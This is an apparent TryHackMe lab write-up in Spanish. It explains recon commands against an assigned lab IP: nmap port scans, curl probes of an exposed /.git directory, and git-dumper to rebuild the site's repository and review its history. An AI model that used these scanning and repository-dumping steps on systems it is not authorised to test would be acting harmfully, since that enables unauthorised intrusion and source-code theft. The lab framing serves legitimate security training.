# Comandos explicados — LAB-022

Ejecutar únicamente contra la instancia asignada en TryHackMe y mientras esté activa. Sustituye la IP si la sala entrega una nueva.

## 1. Escaneo inicial

```bash
nmap --top-ports 100 -sC -sV -oN 02-Reconocimiento/nmap-top100.txt 10.65.167.16
```

Consulta los puertos comunes, prueba scripts básicos y detecta versiones. `-oN` guarda la salida legible en el proyecto.

## 2. Página principal y metadatos Git

```bash
curl -sS -i http://10.65.167.16:8080/
curl -sS -i http://10.65.167.16:8080/.git/HEAD
```

`-i` muestra las cabeceras HTTP junto con el cuerpo. La respuesta de `/.git/HEAD` permitió verificar la exposición del repositorio.

## 3. Probar clonación convencional

```bash
git clone http://10.65.167.16:8080/.git 02-Reconocimiento/byte-lotus-source
```

En esta máquina devolvió 404 porque el servidor no ofrecía el transporte smart HTTP de Git.

## 4. Recuperar el repositorio publicado

```bash
pipx run git-dumper http://10.65.167.16:8080/.git/ 02-Reconocimiento/git-dump
```

La herramienta descarga los objetos Git accesibles y reconstruye los archivos. **No publiques esa carpeta**: el README recuperado contiene la bandera de la sala y `.gitignore` excluye el directorio.

## 5. Revisar la historia y los archivos

```bash
git -C 02-Reconocimiento/git-dump log --oneline --all --stat
find 02-Reconocimiento/git-dump -maxdepth 3 -type f -not -path '*/.git/*' -printf '%P\n' | sort
```

El primer comando resume commits y cambios; el segundo lista los archivos reconstruidos sin enumerar metadatos internos de `.git`.

## 6. Revisar la ruta API declarada

```bash
curl -sS -i http://10.65.167.16:8080/api/guest
```

La ruta respondió 404. El código cliente solo declaraba el endpoint y no implementaba una solicitud activa.

## 7. Escaneo completo de puertos

```bash
nmap -p- --open -T4 -oN 02-Reconocimiento/nmap-full.txt 10.65.167.16
```

Comprueba todos los puertos TCP y guarda los que aparecen abiertos. Puede tardar varios minutos; se ejecutó después del reconocimiento inicial.
